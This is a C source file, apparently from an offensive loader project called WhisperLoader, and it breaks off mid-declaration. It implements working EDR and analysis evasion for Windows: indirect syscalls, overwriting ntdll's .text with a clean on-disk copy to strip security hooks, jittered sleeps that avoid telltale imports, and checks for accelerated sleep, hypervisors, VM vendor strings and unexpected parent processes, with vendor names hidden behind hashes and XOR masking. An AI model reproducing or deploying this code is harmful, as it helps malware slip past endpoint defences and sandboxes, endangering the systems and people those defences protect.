// Copyright 2026 WhisperLoader contributors
// WhisperLoader - Licensed under the Apache License, Version 2.0
// https://github.com/Maldev-Academy/WhisperLoader

#include "Common.h"
#if defined(__GNUC__)
#include <cpuid.h>                  // __cpuid_count: the hypervisor leaves (0x40000000+) that __get_cpuid() refuses
#endif

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// Local memory (no heap APIs): page-granular RW private memory, wiped on free.

PVOID WlAllocLocal(IN SIZE_T cb)
{
    PVOID       p       = NULL;
    SIZE_T      s       = (cb + 0xFFF) & ~(SIZE_T)0xFFF;
    NTSTATUS    ntStatus;

    INITIALIZE_SYSCALL(g_Syscalls.ntAllocateVirtualMemory);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), &p, 0, &s, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    return NT_SUCCESS(ntStatus) ? p : NULL;              // private MEM_COMMIT memory is zero on first touch
}

VOID WlFreeLocal(IN PVOID p, IN SIZE_T cb)
{
    SIZE_T      s       = 0;

    if (!p) return;

    if (cb) WlSecureZero(p, cb);

    INITIALIZE_SYSCALL(g_Syscalls.ntFreeVirtualMemory);
    (VOID)INVOKE_SYSCALL(NtCurrentProcess(), &p, &s, MEM_RELEASE);
}

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// Randomness / delays / strings

static VOID WlCpuid(IN UINT32 uLeaf, OUT UINT32 r[4])
{
#if defined(_MSC_VER)
    __cpuidex((INT *)r, (INT)uLeaf, 0);                    // <intrin.h>: EAX EBX ECX EDX
#else
    UINT32      a, b, c, d;                                 // the macro wants plain lvalues
    __cpuid_count(uLeaf, 0, a, b, c, d);
    r[0] = a;
    r[1] = b;
    r[2] = c;
    r[3] = d;
#endif
}

//
// RDRAND where the processor has it (CPUID leaf 1, ECX bit 30: without it the instruction is #UD), retried a
// bounded number of times because the entropy source can be busy; the timestamp counter otherwise.
//
UINT32 WlRand32(VOID)
{
    UINT32  r[4]   = { 0 },
            u      = 0;
    INT     i      = 0;

    WlCpuid(1, r);
    if (r[2] & 0x40000000u)
    {
        for (i = 0; i < 10; i++)
        {
            if (_rdrand32_step(&u)) return u;
        }
    }

    return (UINT32)__rdtsc();
}

ULONG WlDelayMs(IN ULONG uMinMs, IN ULONG uMaxMs)
{
    LARGE_INTEGER   li      = { 0 };
    ULONG           uMs     = uMinMs + (ULONG)(WlRand32() % (uMaxMs - uMinMs + 1));

    li.QuadPart = -(LONGLONG)uMs * 10000LL;
    INITIALIZE_SYSCALL(g_Syscalls.ntDelayExecution);
    (VOID)INVOKE_SYSCALL(FALSE, &li);                       // not alertable: no APC may cut the delay short
    return uMs;
}

//
// --sleep-base: one sleep of base + 0..50 % (NtDelayExecution, RDRAND jitter: no Sleep import, no rand()/GetTickCount).
// Called before target discovery, after every 16th TNC chunk and before the Flipper's protection flip.
//
ULONG WlSleepJitter(VOID)
{
#if WL_SLEEP_BASE_MS
    return WlDelayMs(WL_SLEEP_BASE_MS, WL_SLEEP_BASE_MS + WL_SLEEP_BASE_MS / 2);
#else
    return 0;
#endif
}

VOID WlInitUnicodeString(OUT PUNICODE_STRING us, IN PCWSTR pwsz)
{
    if (pwsz)
    {
        us->Length        = (USHORT)(wcslen(pwsz) * sizeof(WCHAR));
        us->MaximumLength = (USHORT)(us->Length + sizeof(WCHAR));
    }
    else
    {
        us->Length        = 0;
        us->MaximumLength = 0;
    }

    us->Buffer = (PWSTR)pwsz;
}

BOOL WlQueryBasicInfo(OUT PWL_SYSTEM_BASIC_INFORMATION pInfo)
{
    ULONG           uRet    = 0;
    NTSTATUS        ntStatus;

    INITIALIZE_SYSCALL(g_Syscalls.ntQuerySystemInformation);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(SystemBasicInformation, pInfo, (ULONG_PTR)sizeof(*pInfo), &uRet);
    return NT_SUCCESS(ntStatus) ? TRUE : FALSE;
}

//
// NtQuerySystemInformation(SystemInformation) wrapper. Dry-run to size the buffer,
// then grow it on STATUS_INFO_LENGTH_MISMATCH until the call succeeds.
//
BOOL RunNtQuerySystemInformation(OUT PVOID* ppSystemInformation, IN SYSTEM_INFORMATION_CLASS cls)
{
    PVOID       pBuffer     = NULL;
    ULONG       uBufferSize = 0;
    NTSTATUS    ntStatus    = STATUS_SUCCESS;
    BOOL        bResult     = FALSE;

    if (!ppSystemInformation)
        return FALSE;

    *ppSystemInformation = NULL;

    INITIALIZE_SYSCALL(g_Syscalls.ntQuerySystemInformation);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(cls, NULL, 0, &uBufferSize);
    if (!NT_SUCCESS(ntStatus) && ntStatus != STATUS_INFO_LENGTH_MISMATCH)
    {
        DBG("[!] NtQuerySystemInformation Dry Run Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    if (!uBufferSize)
        uBufferSize = 0x10000;                             // the dry run may not name a size

    if (!(pBuffer = WlAllocLocal(uBufferSize)))
    {
        DBG("[!] WlAllocLocal Failed");
        goto _END_OF_FUNC;
    }

    // Keep growing the buffer until it fits (the query refills it, nothing to copy); the growth is bounded
    for (INT iAttempt = 0; ; iAttempt++)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntQuerySystemInformation);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(cls, pBuffer, uBufferSize, &uBufferSize);
        if (ntStatus != STATUS_INFO_LENGTH_MISMATCH)
            break;

        WlFreeLocal(pBuffer, 0);
        pBuffer = NULL;
        if (iAttempt == 16 || uBufferSize > (ULONG_MAX >> 1))
        {
            DBG("[!] NtQuerySystemInformation: The Buffer Size Does Not Settle");
            goto _END_OF_FUNC;
        }
        uBufferSize *= 2;
        if (!(pBuffer = WlAllocLocal(uBufferSize)))
        {
            DBG("[!] WlAllocLocal Failed");
            goto _END_OF_FUNC;
        }
    }

    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtQuerySystemInformation Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    *ppSystemInformation = pBuffer;
    bResult = TRUE;

_END_OF_FUNC:
    if (!bResult && pBuffer)
        WlFreeLocal(pBuffer, 0);
    return bResult;
}

BOOL WlHashInList(const UINT32 *pHashes, UINT32 uCount, UINT32 uHash)
{
    UINT32 uIdx;

    for (uIdx = 0; uIdx < uCount; uIdx++)
    {
        if (pHashes[uIdx] == uHash)
            return TRUE;
    }

    return FALSE;
}

static WCHAR WlUpperW(IN WCHAR w)
{
    return (w >= L'a' && w <= L'z') ? (WCHAR)(w - 0x20) : w;
}

//
// The file name of a counted image name (SYSTEM_PROCESS_INFORMATION.ImageName: Length in bytes, possibly a
// whole path, not necessarily NUL-terminated), copied into wzName and NUL terminated. NULL when there is
// none or it does not fit.
//
PWSTR WlImageBaseName(IN const UNICODE_STRING* pusImage, OUT PWSTR wzName, IN ULONG cchName)
{
    size_t  cchBase  = WlBaseName16((const uint16_t *)pusImage->Buffer, pusImage->Length / sizeof(WCHAR), (uint16_t *)wzName, cchName);

    return cchBase ? wzName : NULL;
}

//
// The PEB loader block hands out NT paths ("\Device\HarddiskVolumeN\..."). Resolve the device prefix
// against the "\??\X:" symbolic links (X in C..Z) and rewrite it as a Win32 drive path. Any other path
// is copied unchanged. FALSE when the result does not fit in cchMax WCHARs.
//
BOOL WlNtPathToDosPath(IN PCWSTR pwszPath, OUT PWSTR pwszDos, IN ULONG cchMax)
{
    WCHAR               wzLink[8]       = L"\\??\\C:";
    WCHAR               wzTarget[MAX_PATH] = { 0 };
    UNICODE_STRING      usLink          = { 0 };
    UNICODE_STRING      usTarget        = { 0 };
    OBJECT_ATTRIBUTES   oa              = { 0 };
    HANDLE              hLink           = NULL;
    NTSTATUS            ntStatus        = STATUS_SUCCESS;
    ULONG               cchPath         = 0,
                        cchTarget       = 0,
                        i               = 0;

    if (!pwszPath || !pwszDos || !cchMax)
        return FALSE;

    cchPath = (ULONG)wcslen(pwszPath);

    for (i = L'C'; i <= L'Z'; i++)
    {
        wzLink[4]     = (WCHAR)i;
        WlInitUnicodeString(&usLink, wzLink);
        InitializeObjectAttributes(&oa, &usLink, OBJ_CASE_INSENSITIVE, NULL, NULL);

        INITIALIZE_SYSCALL(g_Syscalls.ntOpenSymbolicLinkObject);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hLink, (ULONG_PTR)SYMBOLIC_LINK_QUERY, &oa);
        if (NT_SUCCESS(ntStatus))
        {
            usTarget.MaximumLength = sizeof(wzTarget);
            usTarget.Buffer        = wzTarget;

            INITIALIZE_SYSCALL(g_Syscalls.ntQuerySymbolicLinkObject);
            ntStatus = (NTSTATUS)INVOKE_SYSCALL(hLink, &usTarget, NULL);

            INITIALIZE_SYSCALL(g_Syscalls.ntClose);
            (VOID)INVOKE_SYSCALL(hLink);

            if (!NT_SUCCESS(ntStatus))
                continue;

            wzTarget[usTarget.Length / sizeof(WCHAR)] = L'\0';
            cchTarget = usTarget.Length / sizeof(WCHAR);

            // Prefix match, case-insensitive (device names are uppercase, the path may not be)
            if (cchTarget == 0 || cchTarget > cchPath)
                continue;

            for (ULONG u = 0; u < cchTarget; u++)
            {
                if (WlUpperW(pwszPath[u]) != wzTarget[u])
                    goto _NEXT_DRIVE;
            }

            // ... and it ends at a separator: \Device\HarddiskVolume1 is not the volume of \Device\HarddiskVolume12\...
            if (cchPath != cchTarget && pwszPath[cchTarget] != L'\\')
                goto _NEXT_DRIVE;

            if (cchPath - cchTarget + 3 > cchMax)
                return FALSE;

            pwszDos[0] = (WCHAR)i;
            pwszDos[1] = L':';
            memcpy(pwszDos + 2, pwszPath + cchTarget, (cchPath - cchTarget + 1) * sizeof(WCHAR));
            return TRUE;
        }

_NEXT_DRIVE:;
    }

    // Not a drive-backed path: copy unchanged
    if (cchPath + 1 > cchMax)
        return FALSE;

    memcpy(pwszDos, pwszPath, (cchPath + 1) * sizeof(WCHAR));
    return TRUE;
}

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// --unhook-ntdll (FreshCopy): EDRs hook the ntdll.syscall stubs of every process. A second image of the on-disk
// ntdll.dll is mapped (NtCreateFile -> NtCreateSection(SEC_IMAGE) -> NtMapViewOfSection) and its clean .text is copied
// over the mapped one, then the view is released. The file is opened by the path the loader itself used (PEB loader
// block), so no path literal exists. Runs before InitializeFunctionsGlobal: the six syscalls it needs are resolved
// locally (Halo's Gate covers hooked stubs). The .text window is PAGE_READWRITE, never RWX. Fail-closed.

#if WL_UNHOOK_NTDLL
//
// Make [pLive, +cb) writable, copy the same range from the fresh image over it and restore the old protection.
// Both protection changes are syscalls entered through pGadget, a 'syscall' instruction of ntdll, so pGadget must
// not lie in a page this call makes writable: a writable page is not executable on x64. FALSE on failure; the
// range is then left writable, which ends the process at its next call into ntdll.
//
static BOOL WlPatchRange(IN PBYTE pLive, IN PBYTE pFresh, IN SIZE_T cb, IN PNT_SYSCALL pProtect, IN PVOID pGadget, OUT PULONG puOldProtect)
{
    NT_SYSCALL  sc              = *pProtect;         // NtProtectVirtualMemory's number, entered through pGadget
    PVOID       pRegion         = pLive;
    SIZE_T      cbRegion        = cb;
    ULONG       uOldProtect     = 0x00,
                uTmp            = 0x00;
    NTSTATUS    ntStatus;

    sc.pSyscallInstAddress = pGadget;

    INITIALIZE_SYSCALL(sc);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), &pRegion, &cbRegion, PAGE_READWRITE, &uOldProtect);
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] Unhook: NtProtectVirtualMemory Failed With Error: 0x%.8X", (UINT)(ntStatus));
        return FALSE;
    }

    // Copied by hand, volatile on purpose: this runs while ntdll's .text is not executable, so no function of
    // another module may be called here, and GCC would turn a plain copy loop into a call to memcpy.
    for (SIZE_T cbIdx = 0; cbIdx < cbRegion; cbIdx++)
        ((volatile BYTE*)pRegion)[cbIdx] = pFresh[((PBYTE)pRegion - pLive) + cbIdx];

    INITIALIZE_SYSCALL(sc);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), &pRegion, &cbRegion, uOldProtect, &uTmp);
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] Unhook: Protection Restore Failed With Error: 0x%.8X", (UINT)(ntStatus));
        return FALSE;
    }

    *puOldProtect = uOldProtect;
    return TRUE;
}

//
// Copy the pages in [ulFirst, ulEnd) from the fresh image, in maximal runs that avoid ulSkip1 and ulSkip2.
//
static BOOL WlPatchPages(IN ULONG_PTR ulFirst, IN ULONG_PTR ulEnd, IN ULONG_PTR ulSkip1, IN ULONG_PTR ulSkip2,
                         IN HMODULE hNtdll, IN PVOID pFresh, IN PNT_SYSCALL pProtect, IN PVOID pGadget, OUT PULONG puOldProtect)
{
    ULONG_PTR   ulStart     = 0x00;

    for (ULONG_PTR ulPage = ulFirst; ulPage <= ulEnd; ulPage += WL_PAGE_SIZE)
    {
        BOOL    bCopy = (ulPage < ulEnd) && (ulPage != ulSkip1) && (ulPage != ulSkip2) ? TRUE : FALSE;

        if (bCopy && !ulStart)
            ulStart = ulPage;

        if (!bCopy && ulStart)
        {
            if (!WlPatchRange((PBYTE)ulStart, (PBYTE)pFresh + (ulStart - (ULONG_PTR)hNtdll), ulPage - ulStart, pProtect, pGadget, puOldProtect))
                return FALSE;

            ulStart = 0x00;
        }
    }

    return TRUE;
}

//
// A 'syscall' instruction of ntdll on a page other than ulPage, taken from a function that is resolved by hash
// like every other. NULL when every candidate shares that page.
//
static PVOID WlSyscallOutsidePage(IN ULONG_PTR ulPage)
{
    static const UINT64  uHashes[]  = { WLH_NTSETIOCOMPLETION, WLH_NTCREATENAMEDPIPEFILE, WLH_NTGETCONTEXTTHREAD,
                                        WLH_NTCREATEUSERPROCESS, WLH_NTQUERYINFORMATIONWORKERFACTORY };
    NT_SYSCALL           sc         = { 0 };

    for (ULONG ulIdx = 0; ulIdx < ARRAYSIZE(uHashes); ulIdx++)
    {
        if (InitializeIndirectSyscall(uHashes[ulIdx], &sc) &&
            ((ULONG_PTR)sc.pSyscallInstAddress & ~(ULONG_PTR)(WL_PAGE_SIZE - 1)) != ulPage)
            return sc.pSyscallInstAddress;
    }

    return NULL;
}
#endif // WL_UNHOOK_NTDLL

BOOL WlFreshText(IN HMODULE hNtdll)
{
#if WL_UNHOOK_NTDLL
    NT_SYSCALL              scFile           = { 0 },
                            scSection        = { 0 },
                            scMap            = { 0 },
                            scUnmap          = { 0 },
                            scProtect        = { 0 },
                            scClose          = { 0 };
    WCHAR                   wzPath[MAX_PATH]     = { 0 },
                            wzFile[MAX_PATH + 4] = { 0 };       // "\??\" + drive path: the form NtCreateFile takes
    UNICODE_STRING          usFile           = { 0 };
    OBJECT_ATTRIBUTES       oa               = { 0 };
    IO_STATUS_BLOCK         IoStatusBlock    = { 0 };
    HANDLE                  hFile            = NULL,
                            hSection         = NULL;
    PVOID                   pFresh           = NULL,
                            pRegion          = NULL;
    SIZE_T                  cbView           = 0,
                            cbRegion         = 0;
    PIMAGE_NT_HEADERS       pLiveHeaders     = NULL,
                            pNtHeaders       = NULL;
    PIMAGE_SECTION_HEADER   pSection         = NULL;
    ULONG                   uIndex           = 0,
                            uOldProtect      = 0;
    BOOL                    bResult          = FALSE;
    NTSTATUS                ntStatus;

    if (!GetModuleInfoFromHandle(hNtdll, NULL, wzPath))
    {
        DBG("[!] Unhook: GetModuleInfoFromHandle Failed");
        return FALSE;
    }

    if (!InitializeIndirectSyscall(WLH_NTCREATEFILE, &scFile) ||
        !InitializeIndirectSyscall(WLH_NTCREATESECTION, &scSection) ||
        !InitializeIndirectSyscall(WLH_NTMAPVIEWOFSECTION, &scMap) ||
        !InitializeIndirectSyscall(WLH_NTUNMAPVIEWOFSECTION, &scUnmap) ||
        !InitializeIndirectSyscall(WLH_NTPROTECTVIRTUALMEMORY, &scProtect) ||
        !InitializeIndirectSyscall(WLH_NTCLOSE, &scClose))
    {
        DBG("[!] Unhook: Syscall Resolution Failed");
        return FALSE;
    }

    // The loader block gives ntdll's location as a drive path (C:\...) or as an NT path (\Device\..., \??\...).
    // NtCreateFile takes only NT paths, so a drive path gets the "\??\" prefix. No syscall is involved: the global
    // syscall table is resolved later, by InitializeFunctionsGlobal.
    if (wzPath[0] == L'\\')
    {
        memcpy(wzFile, wzPath, (wcslen(wzPath) + 1) * sizeof(WCHAR));
    }
    else if (wzPath[1] == L':')
    {
        memcpy(wzFile, L"\\??\\", 4 * sizeof(WCHAR));
        memcpy(wzFile + 4, wzPath, (wcslen(wzPath) + 1) * sizeof(WCHAR));
    }
    else
    {
        DBG("[!] Unhook: Unexpected ntdll Path");
        return FALSE;
    }

    WlInitUnicodeString(&usFile, wzFile);
    InitializeObjectAttributes(&oa, &usFile, OBJ_CASE_INSENSITIVE, NULL, NULL);

    INITIALIZE_SYSCALL(scFile);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hFile, (ULONG_PTR)(FILE_READ_DATA | SYNCHRONIZE), &oa, &IoStatusBlock, NULL,
                                        FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, FILE_OPEN,
                                        WL_FILE_NON_DIRECTORY_FILE | WL_FILE_SYNCHRONOUS_IO_NONALERT, NULL, (ULONG_PTR)0);
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] Unhook: NtCreateFile Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    INITIALIZE_SYSCALL(scSection);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hSection, (ULONG_PTR)WL_SECTION_MAP_READ, NULL, NULL, PAGE_READONLY, WL_SEC_IMAGE, hFile);

    INITIALIZE_SYSCALL(scClose);
    (VOID)INVOKE_SYSCALL(hFile);                           // the section keeps the file referenced
    hFile = NULL;

    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] Unhook: NtCreateSection Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    INITIALIZE_SYSCALL(scMap);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hSection, NtCurrentProcess(), &pFresh, (ULONG_PTR)0, (SIZE_T)0, NULL, &cbView,
                                        (ULONG_PTR)WL_VIEW_SHARE, (ULONG_PTR)0, PAGE_READONLY);

    INITIALIZE_SYSCALL(scClose);
    (VOID)INVOKE_SYSCALL(hSection);
    hSection = NULL;

    if (!NT_SUCCESS(ntStatus) || !pFresh)
    {
        DBG("[!] Unhook: NtMapViewOfSection Failed With Error: 0x%.8X", (UINT)(ntStatus));
        pFresh = NULL;
        goto _END_OF_FUNC;
    }

    // The range to restore is the .text of the live image, read from its own headers. The file on disk is only
    // usable when it is the same build (same timestamp, checksum and image size): after a pending update it is a
    // different file, and its bytes would not belong under the mapped one.
    pLiveHeaders = (PIMAGE_NT_HEADERS)((PBYTE)hNtdll + ((PIMAGE_DOS_HEADER)hNtdll)->e_lfanew);
    pNtHeaders   = (PIMAGE_NT_HEADERS)((PBYTE)pFresh + ((PIMAGE_DOS_HEADER)pFresh)->e_lfanew);

    if (pLiveHeaders->FileHeader.TimeDateStamp != pNtHeaders->FileHeader.TimeDateStamp ||
        pLiveHeaders->OptionalHeader.CheckSum      != pNtHeaders->OptionalHeader.CheckSum      ||
        pLiveHeaders->OptionalHeader.SizeOfImage   != pNtHeaders->OptionalHeader.SizeOfImage)
    {
        DBG("[!] Unhook: ntdll.dll On Disk Is Not The Mapped Build");
        goto _END_OF_FUNC;
    }

    pSection = IMAGE_FIRST_SECTION(pLiveHeaders);

    for (uIndex = 0; uIndex < pLiveHeaders->FileHeader.NumberOfSections; uIndex++)
    {
        if (*(ULONG *)pSection[uIndex].Name != WL_SEC_TEXT_NAME)
            continue;

        pRegion  = (PBYTE)hNtdll + pSection[uIndex].VirtualAddress;
        cbRegion = pSection[uIndex].Misc.VirtualSize;
        break;
    }

    if (!pRegion || !cbRegion)
    {
        DBG("[!] Unhook: .text Section Not Found");
        goto _END_OF_FUNC;
    }

    {
        ULONG_PTR   ulFirst     = ((ULONG_PTR)pRegion) & ~(ULONG_PTR)(WL_PAGE_SIZE - 1),
                    ulEnd       = ((ULONG_PTR)pRegion + cbRegion + WL_PAGE_SIZE - 1) & ~(ULONG_PTR)(WL_PAGE_SIZE - 1),
                    ulPage1     = ((ULONG_PTR)scProtect.pSyscallInstAddress) & ~(ULONG_PTR)(WL_PAGE_SIZE - 1),
                    ulPage2     = 0x00;
        PVOID       pGadget2    = WlSyscallOutsidePage(ulPage1);

        if (pGadget2)
            ulPage2 = (ULONG_PTR)pGadget2 & ~(ULONG_PTR)(WL_PAGE_SIZE - 1);

#if WL_DEBUG
        // How much of the live .text is patched at all, for the log: nothing of interest on a machine without hooks
        {
            PBYTE       pLiveText   = (PBYTE)pRegion,
                        pFreshText  = (PBYTE)pFresh + ((PBYTE)pRegion - (PBYTE)hNtdll);
            ULONG_PTR   ulIdx       = 0x00,
                        ulDiff      = 0x00;

            for (ulIdx = 0; ulIdx < cbRegion; ulIdx++)
                ulDiff += (pLiveText[ulIdx] != pFreshText[ulIdx]) ? 1 : 0;

            DBG("[i] Unhook: Live .text Differs From The On-Disk File In %lu Bytes", (ULONG)ulDiff);
        }
#endif

        // Writable means not executable on x64, and each protection change is a syscall that runs an
        // instruction inside this very .text: the page holding that instruction has to stay executable while
        // the others are written. So: everything but the two gadget pages, restored through gadget 1; then
        // gadget 2's page through gadget 1, and gadget 1's page through gadget 2.
        if (!WlPatchPages(ulFirst, ulEnd, ulPage1, ulPage2, hNtdll, pFresh, &scProtect, scProtect.pSyscallInstAddress, &uOldProtect))
            goto _END_OF_FUNC;

        if (ulPage1 >= ulFirst && ulPage1 < ulEnd)
        {
            if (!pGadget2)
            {
                DBG("[i] Unhook: Page 0x%p Left As It Is - No Syscall Instruction Outside It", (PVOID)ulPage1);
            }
            else if ((ulPage2 >= ulFirst && ulPage2 < ulEnd &&
                      !WlPatchPages(ulPage2, ulPage2 + WL_PAGE_SIZE, 0, 0, hNtdll, pFresh, &scProtect, scProtect.pSyscallInstAddress, &uOldProtect)) ||
                     !WlPatchPages(ulPage1, ulPage1 + WL_PAGE_SIZE, 0, 0, hNtdll, pFresh, &scProtect, pGadget2, &uOldProtect))
            {
                goto _END_OF_FUNC;
            }
        }
    }

    DBG("[+] Unhook: Fresh .text Restored (%lu bytes, protection 0x%X)", (ULONG)cbRegion, (UINT)(uOldProtect));
    bResult = TRUE;

_END_OF_FUNC:
    if (pFresh)
    {
        INITIALIZE_SYSCALL(scUnmap);                       // mandatory: the view is a second ntdll image otherwise
        (VOID)INVOKE_SYSCALL(NtCurrentProcess(), pFresh);
    }
    if (hSection)
    {
        INITIALIZE_SYSCALL(scClose);
        (VOID)INVOKE_SYSCALL(hSection);
    }
    if (hFile)
    {
        INITIALIZE_SYSCALL(scClose);
        (VOID)INVOKE_SYSCALL(hFile);
    }
    return bResult;
#else
    (void)hNtdll;
    return FALSE;
#endif
}

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// The global rule: one function evaluated before anything else; any failed
// check exits silently with code 0. Each block is compiled only when its Generated.h switch is non-zero.

#if WL_SLEEP_MS_MAX || WL_NOTBEFORE_FT || WL_KILLDATE_FT || WL_SANDBOX_CHECKS
static BOOL WlQueryTimeOfDay(OUT PWL_SYSTEM_TIMEOFDAY_INFORMATION pInfo)
{
    ULONG           uRet    = 0;
    NTSTATUS        ntStatus;

    INITIALIZE_SYSCALL(g_Syscalls.ntQuerySystemInformation);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(SystemTimeOfDayInformation, pInfo, (ULONG_PTR)sizeof(*pInfo), &uRet);
    return NT_SUCCESS(ntStatus) ? TRUE : FALSE;
}
#endif

#if WL_NO_VM
//
// CPUID: hypervisor present bit (leaf 1, ECX bit 31) and the hypervisor vendor string (leaf 0x40000000, EBX ECX EDX).
// The vendor is compared through its CRC, so no vendor name exists in the binary.
//
static BOOL WlIsVmCpuid(VOID)
{
    UINT32  r[4]   = { 0 };
    UCHAR   Hv[12] = { 0 };

    WlCpuid(1, r);
    if (!(r[2] & 0x80000000u))                             // reserved, zero on bare metal
        return FALSE;

    WlCpuid(0x40000000, r);
    memcpy(Hv, &r[1], sizeof(Hv));
    return WlHashInList(WL_HV_VENDOR_HASHES, WL_HV_VENDOR_COUNT, WlCrc32b(Hv, sizeof(Hv))) ? TRUE : FALSE;
}
#endif

#if WL_ANTI_PARENT
//
// Parent process check: InheritedFromUniqueProcessId -> that process' image name in the system process list
// -> hash against the expected launchers (WL_PARENT_HASHES). Unknown parent, exited parent, any other
// image: fail closed.
//
static BOOL WlCheckParent(VOID)
{
    PROCESS_BASIC_INFORMATION   Pbi             = { 0 };
    PVOID                       pInfo           = NULL;
    PSYSTEM_PROCESS_INFORMATION pProc           = NULL;
    HANDLE                      hParent         = NULL;
    WCHAR                       wzName[64]      = { 0 };
    NTSTATUS                    ntStatus;
    BOOL                        bResult         = FALSE;

    INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationProcess);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), (ULONG_PTR)ProcessBasicInformation, &Pbi, (ULONG_PTR)sizeof(Pbi), NULL);
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtQueryInformationProcess Failed With Error: 0x%.8X", (UINT)(ntStatus));
        return FALSE;
    }

    hParent = Pbi.InheritedFromUniqueProcessId;
    if (!hParent || !RunNtQuerySystemInformation(&pInfo, SystemProcessInformation))
        goto _END_OF_FUNC;

    pProc = (PSYSTEM_PROCESS_INFORMATION)pInfo;
    while (TRUE)
    {
        // ImageName is counted, not necessarily NUL-terminated, and can be a whole path: the file name alone is hashed
        if (pProc->UniqueProcessId == hParent &&
            WlImageBaseName(&pProc->ImageName, wzName, ARRAYSIZE(wzName)))
        {
            bResult = WlHashInList(WL_PARENT_HASHES, WL_PARENT_COUNT, HashIStringW(wzName)) ? TRUE : FALSE;
            break;
        }

        if (!pProc->NextEntryOffset)
            break;

        pProc = (PSYSTEM_PROCESS_INFORMATION)((PBYTE)pProc + pProc->NextEntryOffset);
    }

_END_OF_FUNC:
    if (pInfo) WlFreeLocal(pInfo, 0);
    return bResult;
}
#endif

BOOL WlGlobalRule(VOID)
{
    // 0. Optional clock check (--sleep): a sleep that barely moved means the delay was hooked/accelerated (sandbox)
#if WL_SLEEP_MS_MAX
    {
        WL_SYSTEM_TIMEOFDAY_INFORMATION Tdi = { 0 };
        ULONGLONG                       ullT0 = 0, ullT1 = 0;
        ULONG                           uMs  = 0;

        if (!WlQueryTimeOfDay(&Tdi))
        {
            DBG("[!] Rule Failed: Clock Query");
            return FALSE;
        }
        ullT0 = (ULONGLONG)Tdi.CurrentTime.QuadPart;
        uMs = WlDelayMs(WL_SLEEP_MS_MIN, WL_SLEEP_MS_MAX);
        if (!WlQueryTimeOfDay(&Tdi))
        {
            DBG("[!] Rule Failed: Clock Query");
            return FALSE;
        }
        ullT1 = (ULONGLONG)Tdi.CurrentTime.QuadPart;

        // shortcut: sub-100 ms sleeps sit below the system-clock update granularity, so only longer ones are checked
        if (uMs >= 100 && (ullT1 - ullT0) < (ULONGLONG)uMs * 3 / 4 * 10000)
        {
            DBG("[!] Rule Failed: Sleep Accelerated");
            return FALSE;
        }
    }
#endif

    // 1. Virtual machine: CPUID hypervisor vendor, then VM vendor strings in the SMBIOS tables
#if WL_NO_VM
    if (WlIsVmCpuid())
    {
        DBG("[!] Rule Failed: Hypervisor (CPUID)");
        return FALSE;
    }

    {
        UCHAR                                   szVendors[WL_VM_VENDOR_BYTES];     // decoded, NUL separated
        PWL_SYSTEM_FIRMWARE_TABLE_INFORMATION   pFw = WlAllocLocal(0x10000 + 16);
        NTSTATUS                                ntStatus;
        ULONG                                   uRet;
        BOOL                                    bVm  = FALSE;
        PUCHAR                                  p    = szVendors;

        if (pFw)
        {
            pFw->ProviderSignature   = WL_FIRMWARE_PROVIDER_RSMB;
            pFw->Action              = WL_FIRMWARE_TABLE_GET;
            pFw->TableBufferLength   = 0x10000;

            INITIALIZE_SYSCALL(g_Syscalls.ntQuerySystemInformation);
            ntStatus = (NTSTATUS)INVOKE_SYSCALL(SystemFirmwareTableInformation, pFw, 0x10010, &uRet);
            if (NT_SUCCESS(ntStatus))
            {
                WlXorMask(szVendors, g_WlVmVendors, sizeof(szVendors), WL_STR_MASK);
                while (p < szVendors + sizeof(szVendors) && *p && !bVm)      // the list ends with one NUL: stay inside the array
                {
                    SIZE_T cb = strlen((const char *)p);
                    bVm = WlContainsI(pFw->TableBuffer, pFw->TableBufferLength, p, cb) ? TRUE : FALSE;
                    p += cb + 1;
                }
                WlSecureZero(szVendors, sizeof(szVendors));
            }

            WlFreeLocal(pFw, 0);

            if (bVm)
            {
                DBG("[!] Rule Failed: VM Vendor String");
                return FALSE;
            }
        }
    }
#endif

    // 2. Parent process must be an expected launcher
#if WL_ANTI_PARENT
    if (!WlCheckParent())
    {
        DBG("[!] Rule Failed: Parent Process");
        return FALSE;
    }
#endif

    // 3. Sandbox / analysis environment checks
#if WL_SANDBOX_CHECKS
    {
        DWORD                                       dw              = 0;
        HANDLE                                      hDbgObject      = NULL,
